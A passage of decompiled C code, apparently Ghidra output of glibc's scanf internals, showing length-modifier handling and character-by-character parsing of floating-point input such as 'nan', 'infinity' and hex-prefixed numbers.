            local_218 = local_218 | 3;
            bVar21 = *pbVar26;
            break;
          default:
switchD_080d5633_caseD_4d:
            bVar21 = *param_2;
            pbVar26 = (byte *)param_2;
            break;
          case 0x61:
            bVar21 = *pbVar26;
            if (((bVar21 != 0x73) && (bVar21 != 0x53)) && (bVar21 != 0x5b))
            goto switchD_080d5633_caseD_4d;
            local_218 = local_218 | 0x100;
            break;
          case 0x68:
            bVar21 = *pbVar26;
            if (bVar21 == 0x68) {
              pbVar26 = (byte *)param_2 + 2;
              local_218 = local_218 | 0x200;
              bVar21 = ((byte *)param_2)[2];
            }
            else {
              local_218 = local_218 | 4;
            }
            break;
          case 0x6a:
            local_218 = local_218 | 2;
            bVar21 = *pbVar26;
            break;
          case 0x6c:
            bVar21 = *pbVar26;
            if (bVar21 == 0x6c) {
              pbVar26 = (byte *)param_2 + 2;
              local_218 = local_218 | 3;
              bVar21 = ((byte *)param_2)[2];
            }
            else {
              local_218 = local_218 | 1;
            }
            break;
          case 0x74:
          case 0x7a:
            bVar21 = *pbVar26;
          }
          uVar31 = local_234;
          if (bVar21 == 0) goto switchD_080d5718_caseD_26;
          param_2 = (char *)(pbVar26 + 1);
          if ((local_1ec != 0) ||
             (((bVar21 != 0x5b && (bVar21 != 99)) && ((bVar21 != 0x43 && (bVar21 != 0x6e)))))) {
            local_1d0 = *(undefined4 *)(in_GS_OFFSET + -0x18);
            *(undefined4 *)(in_GS_OFFSET + -0x18) = 0;
            while (local_14c != 0xffffffff) {
              pbVar24 = (byte *)param_1->_IO_read_ptr;
              if (pbVar24 < param_1->_IO_read_end) {
                local_14c = (uint)*pbVar24;
                param_1->_IO_read_ptr = (char *)(pbVar24 + 1);
              }
              else {
                *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                *(undefined4 *)((int)ppuVar27 + -8) = 0x80d710e;
                local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
              }
              if (local_14c == 0xffffffff) {
                local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                goto LAB_080d5762;
              }
              local_16c = local_16c + 1;
              bVar2 = *(byte *)(local_214[0xd] + 1 + local_14c * 2);
joined_r0x080d56dc:
              if ((bVar2 & 0x20) == 0) {
                *(undefined4 *)(in_GS_OFFSET + -0x18) = local_1d0;
                uVar31 = local_234;
                if (local_14c != 0xffffffff) {
                  local_16c = local_16c - 1;
                  *(uint *)((int)ppuVar27 + -4) = local_14c & 0xff;
                  *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
                  *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d570b;
                  _IO_sputbackc();
                  uVar31 = local_234;
                }
                goto LAB_080d570d;
              }
            }
            *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
LAB_080d5762:
            if (*(int *)(in_GS_OFFSET + -0x18) != 4) {
              local_14c = 0xffffffff;
              bVar2 = *(byte *)(local_214[0xd] + -1);
              goto joined_r0x080d56dc;
            }
            goto LAB_080d53e8;
          }
LAB_080d570d:
          puVar12 = local_14;
          local_234 = uVar31;
          switch(bVar21) {
          case 0x25:
            if (local_14c == 0xffffffff) {
LAB_080daa4e:
              *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
              goto LAB_080d53e8;
            }
            pbVar26 = (byte *)param_1->_IO_read_ptr;
            if (pbVar26 < param_1->_IO_read_end) {
              local_14c = (uint)*pbVar26;
              param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
            }
            else {
              *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
              *(undefined4 *)((int)ppuVar27 + -8) = 0x80daa42;
              local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
              uVar31 = local_234;
            }
            local_234 = uVar31;
            if (local_14c == 0xffffffff) goto LAB_080d53e8;
            local_16c = local_16c + 1;
            if (local_14c == 0x25) goto LAB_080d5dfa;
            goto LAB_080d6ab4;
          default:
            goto switchD_080d5718_caseD_26;
          case 0x41:
          case 0x45:
          case 0x46:
          case 0x47:
          case 0x61:
          case 0x65:
          case 0x66:
          case 0x67:
            if (local_14c == 0xffffffff) goto LAB_080daa4e;
            pbVar26 = (byte *)param_1->_IO_read_ptr;
            if (pbVar26 < param_1->_IO_read_end) {
              local_14c = (uint)*pbVar26;
              param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
            }
            else {
              *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
              *(undefined4 *)((int)ppuVar27 + -8) = 0x80da88c;
              local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
            }
            if (local_14c == 0xffffffff) goto LAB_080d53e8;
            local_168 = local_16c + 1;
            if ((local_14c != 0x2d) && (local_14c != 0x2b)) {
              iVar20 = (local_14c & 0xff) * 4;
              local_c0 = (char *)0x0;
              local_20c = '\0';
              local_20a = false;
              iVar9 = local_214[0xe];
LAB_080d61b9:
              if (*(int *)(iVar20 + iVar9) == 0x6e) {
                if (local_e8 == local_c0) {
                  local_10c = (char *)((int)local_e8 << 1);
                  if ((char *)((int)local_e8 << 1) < (char *)0x100) {
                    local_10c = (char *)0x100;
                  }
                  iVar20 = -((int)local_10c * 4 + 0x10);
                  pcVar28 = (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) & 0xfffffff0);
                  puVar6 = (undefined1 *)((int)ppuVar27 + iVar20);
                  if (local_114 != (char *)0x0) {
                    *(char **)((int)ppuVar27 + iVar20 + -4) = local_e8;
                    *(char **)((int)ppuVar27 + iVar20 + -8) = local_114;
                    *(char **)((int)ppuVar27 + iVar20 + -0xc) = pcVar28;
                    *(undefined4 *)((int)ppuVar27 + iVar20 + -0x10) = 0x80d981b;
                    memcpy(*(void **)((int)ppuVar27 + iVar20 + -0xc),
                           *(void **)((int)ppuVar27 + iVar20 + -8),
                           *(size_t *)((int)ppuVar27 + iVar20 + -4));
                    puVar6 = (undefined1 *)((int)ppuVar27 + iVar20);
                  }
                }
                else {
                  local_10c = local_e8;
                  puVar6 = (undefined1 *)ppuVar27;
                  pcVar28 = local_114;
                }
                ppuVar27 = (undefined1 **)puVar6;
                pcVar28[(int)local_c0] = (byte)local_14c;
                local_c4 = local_c0 + 1;
                uVar31 = local_234;
                if (local_21c != 0) {
                  if (local_14c == 0xffffffff) {
                    *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
                  }
                  else {
                    pbVar26 = (byte *)param_1->_IO_read_ptr;
                    if (pbVar26 < param_1->_IO_read_end) {
                      local_148 = (uint)*pbVar26;
                      param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                    }
                    else {
                      *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                      *(undefined4 *)((int)ppuVar27 + -8) = 0x80da9d4;
                      local_148 = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                    }
                    uVar31 = local_234;
                    if ((local_148 != 0xffffffff) &&
                       (*(int *)(local_214[0xe] + (local_148 & 0xff) * 4) == 0x61)) {
                      if (0 < (int)local_21c) {
                        local_21c = local_21c - 1;
                      }
                      if (local_10c == local_c4) {
                        local_108 = (char *)((int)local_c4 << 1);
                        if ((char *)((int)local_c4 << 1) < (char *)0x100) {
                          local_108 = (char *)0x100;
                        }
                        iVar20 = -((int)local_108 * 4 + 0x10);
                        pcVar23 = (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) & 0xfffffff0);
                        puVar6 = (undefined1 *)((int)ppuVar27 + iVar20);
                        if (pcVar28 != (char *)0x0) {
                          *(char **)((int)ppuVar27 + iVar20 + -4) = local_c4;
                          *(char **)((int)ppuVar27 + iVar20 + -8) = pcVar28;
                          *(char **)((int)ppuVar27 + iVar20 + -0xc) = pcVar23;
                          *(undefined4 *)((int)ppuVar27 + iVar20 + -0x10) = 0x80d921f;
                          memcpy(*(void **)((int)ppuVar27 + iVar20 + -0xc),
                                 *(void **)((int)ppuVar27 + iVar20 + -8),
                                 *(size_t *)((int)ppuVar27 + iVar20 + -4));
                          puVar6 = (undefined1 *)((int)ppuVar27 + iVar20);
                        }
                      }
                      else {
                        local_108 = local_10c;
                        pcVar23 = pcVar28;
                        puVar6 = (undefined1 *)ppuVar27;
                      }
                      ppuVar27 = (undefined1 **)puVar6;
                      pcVar23[(int)local_c4] = (char)local_148;
                      pcVar28 = local_c0 + 2;
                      uVar31 = local_234;
                      if (local_21c != 0) {
                        pbVar26 = (byte *)param_1->_IO_read_ptr;
                        if (pbVar26 < param_1->_IO_read_end) {
                          local_14c = (uint)*pbVar26;
                          param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                        }
                        else {
                          *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                          *(undefined4 *)((int)ppuVar27 + -8) = 0x80da430;
                          local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                        }
                        uVar31 = local_234;
                        if ((local_14c != 0xffffffff) &&
                           (local_16c = local_168 + 2,
                           *(int *)(local_214[0xe] + (local_14c & 0xff) * 4) == 0x6e)) {
                          if (local_108 == pcVar28) {
                            local_ec = (char *)((int)pcVar28 * 2);
                            if ((char *)((int)pcVar28 * 2) < (char *)0x100) {
                              local_ec = (char *)0x100;
                            }
                            iVar20 = -((int)local_ec * 4 + 0x10);
                            local_110 = (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) & 0xfffffff0);
                            puVar6 = (undefined1 *)((int)ppuVar27 + iVar20);
                            if (pcVar23 != (char *)0x0) {
                              *(char **)((int)ppuVar27 + iVar20 + -4) = pcVar28;
                              *(char **)((int)ppuVar27 + iVar20 + -8) = pcVar23;
                              *(char **)((int)ppuVar27 + iVar20 + -0xc) =
                                   (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) & 0xfffffff0);
                              *(undefined4 *)((int)ppuVar27 + iVar20 + -0x10) = 0x80d91ca;
                              memcpy(*(void **)((int)ppuVar27 + iVar20 + -0xc),
                                     *(void **)((int)ppuVar27 + iVar20 + -8),
                                     *(size_t *)((int)ppuVar27 + iVar20 + -4));
                              puVar6 = (undefined1 *)((int)ppuVar27 + iVar20);
                            }
                          }
                          else {
                            local_110 = pcVar23;
                            local_ec = local_108;
                            puVar6 = (undefined1 *)ppuVar27;
                          }
                          local_110[(int)pcVar28] = (byte)local_14c;
                          local_d8 = local_c0 + 3;
                          goto LAB_080d77a6;
                        }
                      }
                    }
                  }
                }
                goto switchD_080d5718_caseD_26;
              }
              if (*(int *)(iVar20 + iVar9) == 0x69) {
                if (local_e8 == local_c0) {
                  local_104 = (char *)((int)local_e8 << 1);
                  if ((char *)((int)local_e8 << 1) < (char *)0x100) {
                    local_104 = (char *)0x100;
                  }
                  iVar20 = -((int)local_104 * 4 + 0x10);
                  pcVar28 = (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) & 0xfffffff0);
                  puVar6 = (undefined1 *)((int)ppuVar27 + iVar20);
                  if (local_114 != (char *)0x0) {
                    *(char **)((int)ppuVar27 + iVar20 + -4) = local_e8;
                    *(char **)((int)ppuVar27 + iVar20 + -8) = local_114;
                    *(char **)((int)ppuVar27 + iVar20 + -0xc) = pcVar28;
                    *(undefined4 *)((int)ppuVar27 + iVar20 + -0x10) = 0x80daada;
                    memcpy(*(void **)((int)ppuVar27 + iVar20 + -0xc),
                           *(void **)((int)ppuVar27 + iVar20 + -8),
                           *(size_t *)((int)ppuVar27 + iVar20 + -4));
                    puVar6 = (undefined1 *)((int)ppuVar27 + iVar20);
                  }
                }
                else {
                  local_104 = local_e8;
                  puVar6 = (undefined1 *)ppuVar27;
                  pcVar28 = local_114;
                }
                ppuVar27 = (undefined1 **)puVar6;
                pcVar28[(int)local_c0] = (byte)local_14c;
                local_d4 = local_c0 + 1;
                uVar31 = local_234;
                if (local_21c == 0) goto switchD_080d5718_caseD_26;
                if (local_14c != 0xffffffff) {
                  pbVar26 = (byte *)param_1->_IO_read_ptr;
                  if (pbVar26 < param_1->_IO_read_end) {
                    local_144 = (uint)*pbVar26;
                    param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                  }
                  else {
                    *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                    *(undefined4 *)((int)ppuVar27 + -8) = 0x80daa79;
                    local_144 = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                  }
                  uVar31 = local_234;
                  if ((local_144 == 0xffffffff) ||
                     (*(int *)(local_214[0xe] + (local_144 & 0xff) * 4) != 0x6e))
                  goto switchD_080d5718_caseD_26;
                  if (0 < (int)local_21c) {
                    local_21c = local_21c - 1;
                  }
                  if (local_104 == local_d4) {
                    local_100 = (char *)((int)local_d4 << 1);
                    if ((char *)((int)local_d4 << 1) < (char *)0x100) {
                      local_100 = (char *)0x100;
                    }
                    iVar20 = -((int)local_100 * 4 + 0x10);
                    pcVar23 = (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) & 0xfffffff0);
                    puVar16 = (undefined1 *)((int)ppuVar27 + iVar20);
                    if (pcVar28 != (char *)0x0) {
                      *(char **)((int)ppuVar27 + iVar20 + -4) = local_d4;
                      *(char **)((int)ppuVar27 + iVar20 + -8) = pcVar28;
                      *(char **)((int)ppuVar27 + iVar20 + -0xc) = pcVar23;
                      *(undefined4 *)((int)ppuVar27 + iVar20 + -0x10) = 0x80da9c6;
                      memcpy(*(void **)((int)ppuVar27 + iVar20 + -0xc),
                             *(void **)((int)ppuVar27 + iVar20 + -8),
                             *(size_t *)((int)ppuVar27 + iVar20 + -4));
                      puVar16 = (undefined1 *)((int)ppuVar27 + iVar20);
                    }
                  }
                  else {
                    local_100 = local_104;
                    pcVar23 = pcVar28;
                    puVar16 = (undefined1 *)ppuVar27;
                  }
                  pcVar23[(int)local_d4] = (char)local_144;
                  pcVar28 = local_c0 + 2;
                  ppuVar27 = (undefined1 **)puVar16;
                  uVar31 = local_234;
                  if (local_21c == 0) goto switchD_080d5718_caseD_26;
                  pbVar26 = (byte *)param_1->_IO_read_ptr;
                  if (pbVar26 < param_1->_IO_read_end) {
                    local_14c = (uint)*pbVar26;
                    param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                  }
                  else {
                    *(_IO_FILE **)(puVar16 + -4) = param_1;
                    *(undefined4 *)(puVar16 + -8) = 0x80da96f;
                    local_14c = __uflow(*(_IO_FILE **)(puVar16 + -4));
                  }
                  uVar31 = local_234;
                  if ((local_14c == 0xffffffff) ||
                     (local_16c = local_168 + 2,
                     *(int *)(local_214[0xe] + (local_14c & 0xff) * 4) != 0x66))
                  goto switchD_080d5718_caseD_26;
                  if (0 < (int)local_21c) {
                    local_21c = local_21c - 1;
                  }
                  if (local_100 == pcVar28) {
                    local_ec = (char *)((int)pcVar28 * 2);
                    if ((char *)((int)pcVar28 * 2) < (char *)0x100) {
                      local_ec = (char *)0x100;
                    }
                    iVar20 = -((int)local_ec * 4 + 0x10);
                    local_110 = (char *)((uint)(puVar16 + iVar20 + 0xf) & 0xfffffff0);
                    puVar6 = puVar16 + iVar20;
                    if (pcVar23 != (char *)0x0) {
                      *(char **)(puVar16 + iVar20 + -4) = pcVar28;
                      *(char **)(puVar16 + iVar20 + -8) = pcVar23;
                      *(char **)(puVar16 + iVar20 + -0xc) =
                           (char *)((uint)(puVar16 + iVar20 + 0xf) & 0xfffffff0);
                      *(undefined4 *)(puVar16 + iVar20 + -0x10) = 0x80da551;
                      memcpy(*(void **)(puVar16 + iVar20 + -0xc),*(void **)(puVar16 + iVar20 + -8),
                             *(size_t *)(puVar16 + iVar20 + -4));
                      puVar6 = puVar16 + iVar20;
                    }
                  }
                  else {
                    local_110 = pcVar23;
                    local_ec = local_100;
                    puVar6 = puVar16;
                  }
                  local_110[(int)pcVar28] = (byte)local_14c;
                  local_d8 = local_c0 + 3;
                  if (local_21c != 0) {
                    pbVar26 = (byte *)param_1->_IO_read_ptr;
                    if (pbVar26 < param_1->_IO_read_end) {
                      local_14c = (uint)*pbVar26;
                      param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                    }
                    else {
                      *(_IO_FILE **)(puVar6 + -4) = param_1;
                      *(undefined4 *)(puVar6 + -8) = 0x80da41e;
                      local_14c = __uflow(*(_IO_FILE **)(puVar6 + -4));
                    }
                    if (local_14c == 0xffffffff) {
                      local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                    }
                    else {
                      if (*(int *)(local_214[0xe] + (local_14c & 0xff) * 4) == 0x69) {
                        if (0 < (int)local_21c) {
                          local_21c = local_21c - 1;
                        }
                        if (local_ec == local_d8) {
                          local_fc = (char *)((int)local_d8 << 1);
                          if ((char *)((int)local_d8 << 1) < (char *)0x100) {
                            local_fc = (char *)0x100;
                          }
                          iVar20 = -((int)local_fc * 4 + 0x10);
                          pcVar28 = (char *)((uint)(puVar6 + iVar20 + 0xf) & 0xfffffff0);
                          puVar16 = puVar6 + iVar20;
                          if (local_110 != (char *)0x0) {
                            *(char **)(puVar6 + iVar20 + -4) = local_d8;
                            *(char **)(puVar6 + iVar20 + -8) = local_110;
                            *(char **)(puVar6 + iVar20 + -0xc) = pcVar28;
                            *(undefined4 *)(puVar6 + iVar20 + -0x10) = 0x80da3f7;
                            memcpy(*(void **)(puVar6 + iVar20 + -0xc),
                                   *(void **)(puVar6 + iVar20 + -8),
                                   *(size_t *)(puVar6 + iVar20 + -4));
                            puVar16 = puVar6 + iVar20;
                          }
                        }
                        else {
                          local_fc = local_ec;
                          puVar16 = puVar6;
                          pcVar28 = local_110;
                        }
                        pcVar28[(int)local_d8] = (byte)local_14c;
                        local_d0 = local_c0 + 4;
                        ppuVar27 = (undefined1 **)puVar16;
                        uVar31 = local_234;
                        if (local_21c != 0) {
                          pbVar26 = (byte *)param_1->_IO_read_ptr;
                          if (pbVar26 < param_1->_IO_read_end) {
                            local_140 = (uint)*pbVar26;
                            param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                          }
                          else {
                            *(_IO_FILE **)(puVar16 + -4) = param_1;
                            *(undefined4 *)(puVar16 + -8) = 0x80da395;
                            local_140 = __uflow(*(_IO_FILE **)(puVar16 + -4));
                          }
                          uVar31 = local_234;
                          if ((local_140 != 0xffffffff) &&
                             (*(int *)(local_214[0xe] + (local_140 & 0xff) * 4) == 0x6e)) {
                            if (0 < (int)local_21c) {
                              local_21c = local_21c - 1;
                            }
                            if (local_fc == local_d0) {
                              local_f8 = (char *)((int)local_d0 << 1);
                              if ((char *)((int)local_d0 << 1) < (char *)0x100) {
                                local_f8 = (char *)0x100;
                              }
                              iVar20 = -((int)local_f8 * 4 + 0x10);
                              pcVar23 = (char *)((uint)(puVar16 + iVar20 + 0xf) & 0xfffffff0);
                              puVar6 = puVar16 + iVar20;
                              if (pcVar28 != (char *)0x0) {
                                *(char **)(puVar16 + iVar20 + -4) = local_d0;
                                *(char **)(puVar16 + iVar20 + -8) = pcVar28;
                                *(char **)(puVar16 + iVar20 + -0xc) = pcVar23;
                                *(undefined4 *)(puVar16 + iVar20 + -0x10) = 0x80da280;
                                memcpy(*(void **)(puVar16 + iVar20 + -0xc),
                                       *(void **)(puVar16 + iVar20 + -8),
                                       *(size_t *)(puVar16 + iVar20 + -4));
                                puVar6 = puVar16 + iVar20;
                              }
                            }
                            else {
                              local_f8 = local_fc;
                              pcVar23 = pcVar28;
                              puVar6 = puVar16;
                            }
                            pcVar23[(int)local_d0] = (char)local_140;
                            local_cc = local_c0 + 5;
                            ppuVar27 = (undefined1 **)puVar6;
                            uVar31 = local_234;
                            if (local_21c != 0) {
                              pbVar26 = (byte *)param_1->_IO_read_ptr;
                              if (pbVar26 < param_1->_IO_read_end) {
                                local_13c = (uint)*pbVar26;
                                param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                              }
                              else {
                                *(_IO_FILE **)(puVar6 + -4) = param_1;
                                *(undefined4 *)(puVar6 + -8) = 0x80da229;
                                local_13c = __uflow(*(_IO_FILE **)(puVar6 + -4));
                              }
                              uVar31 = local_234;
                              if ((local_13c != 0xffffffff) &&
                                 (*(int *)(local_214[0xe] + (local_13c & 0xff) * 4) == 0x69)) {
                                if (0 < (int)local_21c) {
                                  local_21c = local_21c - 1;
                                }
                                if (local_f8 == local_cc) {
                                  local_f4 = (char *)((int)local_cc << 1);
                                  if ((char *)((int)local_cc << 1) < (char *)0x100) {
                                    local_f4 = (char *)0x100;
                                  }
                                  iVar20 = -((int)local_f4 * 4 + 0x10);
                                  pcVar28 = (char *)((uint)(puVar6 + iVar20 + 0xf) & 0xfffffff0);
                                  puVar16 = puVar6 + iVar20;
                                  if (pcVar23 != (char *)0x0) {
                                    *(char **)(puVar6 + iVar20 + -4) = local_cc;
                                    *(char **)(puVar6 + iVar20 + -8) = pcVar23;
                                    *(char **)(puVar6 + iVar20 + -0xc) = pcVar28;
                                    *(undefined4 *)(puVar6 + iVar20 + -0x10) = 0x80da2d3;
                                    memcpy(*(void **)(puVar6 + iVar20 + -0xc),
                                           *(void **)(puVar6 + iVar20 + -8),
                                           *(size_t *)(puVar6 + iVar20 + -4));
                                    puVar16 = puVar6 + iVar20;
                                  }
                                }
                                else {
                                  local_f4 = local_f8;
                                  puVar16 = puVar6;
                                  pcVar28 = pcVar23;
                                }
                                pcVar28[(int)local_cc] = (char)local_13c;
                                local_c8 = local_c0 + 6;
                                ppuVar27 = (undefined1 **)puVar16;
                                uVar31 = local_234;
                                if (local_21c != 0) {
                                  pbVar26 = (byte *)param_1->_IO_read_ptr;
                                  if (pbVar26 < param_1->_IO_read_end) {
                                    local_138 = (uint)*pbVar26;
                                    param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                                  }
                                  else {
                                    *(_IO_FILE **)(puVar16 + -4) = param_1;
                                    *(undefined4 *)(puVar16 + -8) = 0x80da217;
                                    local_138 = __uflow(*(_IO_FILE **)(puVar16 + -4));
                                  }
                                  uVar31 = local_234;
                                  if ((local_138 != 0xffffffff) &&
                                     (*(int *)(local_214[0xe] + (local_138 & 0xff) * 4) == 0x74)) {
                                    if (0 < (int)local_21c) {
                                      local_21c = local_21c - 1;
                                    }
                                    if (local_f4 == local_c8) {
                                      local_f0 = (char *)((int)local_c8 << 1);
                                      if ((char *)((int)local_c8 << 1) < (char *)0x100) {
                                        local_f0 = (char *)0x100;
                                      }
                                      iVar20 = -((int)local_f0 * 4 + 0x10);
                                      pcVar23 = (char *)((uint)(puVar16 + iVar20 + 0xf) & 0xfffffff0
                                                        );
                                      ppuVar27 = (undefined1 **)(puVar16 + iVar20);
                                      if (pcVar28 != (char *)0x0) {
                                        *(char **)(puVar16 + iVar20 + -4) = local_c8;
                                        *(char **)(puVar16 + iVar20 + -8) = pcVar28;
                                        *(char **)(puVar16 + iVar20 + -0xc) = pcVar23;
                                        *(undefined4 *)(puVar16 + iVar20 + -0x10) = 0x80da387;
                                        memcpy(*(void **)(puVar16 + iVar20 + -0xc),
                                               *(void **)(puVar16 + iVar20 + -8),
                                               *(size_t *)(puVar16 + iVar20 + -4));
                                        ppuVar27 = (undefined1 **)(puVar16 + iVar20);
                                      }
                                    }
                                    else {
                                      local_f0 = local_f4;
                                      pcVar23 = pcVar28;
                                    }
                                    pcVar23[(int)local_c8] = (char)local_138;
                                    pcVar28 = local_c0 + 7;
                                    uVar31 = local_234;
                                    if (local_21c != 0) {
                                      pbVar26 = (byte *)param_1->_IO_read_ptr;
                                      if (pbVar26 < param_1->_IO_read_end) {
                                        local_14c = (uint)*pbVar26;
                                        param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                                      }
                                      else {
                                        *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                                        *(undefined4 *)((int)ppuVar27 + -8) = 0x80da330;
                                        local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                                      }
                                      uVar31 = local_234;
                                      if ((local_14c != 0xffffffff) &&
                                         (local_16c = local_168 + 7,
                                         *(int *)(local_214[0xe] + (local_14c & 0xff) * 4) == 0x79))
                                      {
                                        if (local_f0 == pcVar28) {
                                          local_ec = (char *)((int)pcVar28 * 2);
                                          if ((char *)((int)pcVar28 * 2) < (char *)0x100) {
                                            local_ec = (char *)0x100;
                                          }
                                          iVar20 = -((int)local_ec * 4 + 0x10);
                                          local_110 = (char *)((uint)((int)ppuVar27 + iVar20 + 0xf)
                                                              & 0xfffffff0);
                                          puVar6 = (undefined1 *)((int)ppuVar27 + iVar20);
                                          if (pcVar23 != (char *)0x0) {
                                            *(char **)((int)ppuVar27 + iVar20 + -4) = pcVar28;
                                            *(char **)((int)ppuVar27 + iVar20 + -8) = pcVar23;
                                            *(char **)((int)ppuVar27 + iVar20 + -0xc) =
                                                 (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) &
                                                         0xfffffff0);
                                            *(undefined4 *)((int)ppuVar27 + iVar20 + -0x10) =
                                                 0x80da322;
                                            memcpy(*(void **)((int)ppuVar27 + iVar20 + -0xc),
                                                   *(void **)((int)ppuVar27 + iVar20 + -8),
                                                   *(size_t *)((int)ppuVar27 + iVar20 + -4));
                                            puVar6 = (undefined1 *)((int)ppuVar27 + iVar20);
                                          }
                                        }
                                        else {
                                          local_110 = pcVar23;
                                          local_ec = local_f0;
                                          puVar6 = (undefined1 *)ppuVar27;
                                        }
                                        local_110[(int)pcVar28] = (byte)local_14c;
                                        local_d8 = local_c0 + 8;
                                        goto LAB_080d77a6;
                                      }
                                    }
                                  }
                                }
                              }
                            }
                          }
                        }
                        goto switchD_080d5718_caseD_26;
                      }
                      *(uint *)(puVar6 + -4) = local_14c & 0xff;
                      *(_IO_FILE **)(puVar6 + -8) = param_1;
                      *(undefined4 *)(puVar6 + -0xc) = 0x80d893f;
                      _IO_sputbackc();
                    }
                  }
                  goto LAB_080d77a6;
                }
                goto LAB_080d9df8;
              }
              if ((local_21c == 0) || (local_14c != 0x30)) {
                local_d8 = local_c0;
                local_b4 = 0;
                local_ad = 'e';
                puVar6 = (undefined1 *)ppuVar27;
              }
              else {
                pcVar28 = local_114;
                puVar16 = (undefined1 *)ppuVar27;
                pcVar23 = local_e8;
                if (local_e8 == local_c0) {
                  pcVar23 = (char *)((int)local_e8 << 1);
                  if (pcVar23 < (char *)0x100) {
                    pcVar23 = (char *)0x100;
                  }
                  iVar20 = -((int)pcVar23 * 4 + 0x10);
                  pcVar28 = (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) & 0xfffffff0);
                  puVar16 = (undefined1 *)((int)ppuVar27 + iVar20);
                  if (local_114 != (char *)0x0) {
                    *(char **)((int)ppuVar27 + iVar20 + -4) = local_e8;
                    *(char **)((int)ppuVar27 + iVar20 + -8) = local_114;
                    *(char **)((int)ppuVar27 + iVar20 + -0xc) = pcVar28;
                    *(undefined4 *)((int)ppuVar27 + iVar20 + -0x10) = 0x80da913;
                    memcpy(*(void **)((int)ppuVar27 + iVar20 + -0xc),
                           *(void **)((int)ppuVar27 + iVar20 + -8),
                           *(size_t *)((int)ppuVar27 + iVar20 + -4));
                    puVar16 = (undefined1 *)((int)ppuVar27 + iVar20);
                  }
                }
                pcVar28[(int)local_c0] = '0';
                local_d8 = local_c0 + 1;
                pbVar26 = (byte *)param_1->_IO_read_ptr;
                if (pbVar26 < param_1->_IO_read_end) {
                  local_14c = (uint)*pbVar26;
                  param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                }
                else {
                  *(_IO_FILE **)(puVar16 + -4) = param_1;
                  *(undefined4 *)(puVar16 + -8) = 0x80da8c2;
                  local_14c = __uflow(*(_IO_FILE **)(puVar16 + -4));
                }
                if (local_14c == 0xffffffff) {
                  local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                }
                else {
                  local_168 = local_168 + 1;
                }
                puVar6 = puVar16;
                if ((((int)local_21c < 1) || (local_21c = local_21c - 1, local_21c != 0)) &&
                   (*(int *)(local_214[0xe] + (local_14c & 0xff) * 4) == 0x78)) {
                  if (pcVar23 == local_d8) {
                    local_e8 = (char *)((int)local_d8 << 1);
                    if ((char *)((int)local_d8 << 1) < (char *)0x100) {
                      local_e8 = (char *)0x100;
                    }
                    iVar20 = -((int)local_e8 * 4 + 0x10);
                    local_114 = (char *)((uint)(puVar16 + iVar20 + 0xf) & 0xfffffff0);
                    puVar6 = puVar16 + iVar20;
                    if (pcVar28 != (char *)0x0) {
                      *(char **)(puVar16 + iVar20 + -4) = local_d8;
                      *(char **)(puVar16 + iVar20 + -8) = pcVar28;
                      *(char **)(puVar16 + iVar20 + -0xc) =
                           (char *)((uint)(puVar16 + iVar20 + 0xf) & 0xfffffff0);
                      *(undefined4 *)(puVar16 + iVar20 + -0x10) = 0x80d9a38;
                      memcpy(*(void **)(puVar16 + iVar20 + -0xc),*(void **)(puVar16 + iVar20 + -8),
                             *(size_t *)(puVar16 + iVar20 + -4));
                      puVar6 = puVar16 + iVar20;
                    }
                  }
                  else {
                    local_114 = pcVar28;
                    local_e8 = pcVar23;
                  }
                  local_114[(int)local_d8] = (byte)local_14c;
                  local_d8 = local_c0 + 2;
                  local_218 = local_218 & 0xffffff7f;
                  if (local_14c == 0xffffffff) {
                    *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
                  }
                  else {
                    pbVar26 = (byte *)param_1->_IO_read_ptr;
                    if (pbVar26 < param_1->_IO_read_end) {
                      local_14c = (uint)*pbVar26;
                      param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
                    }
                    else {
                      *(_IO_FILE **)(puVar6 + -4) = param_1;
                      *(undefined4 *)(puVar6 + -8) = 0x80d9a64;
                      local_14c = __uflow(*(_IO_FILE **)(puVar6 + -4));
                    }
                    if (local_14c == 0xffffffff) {
                      local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                    }
                    else {
                      local_168 = local_168 + 1;
                    }
                  }
                  if (0 < (int)local_21c) {
                    local_21c = local_21c - 1;
                  }
                  local_b4 = 1;
                  local_ad = 'p';
                }
                else {
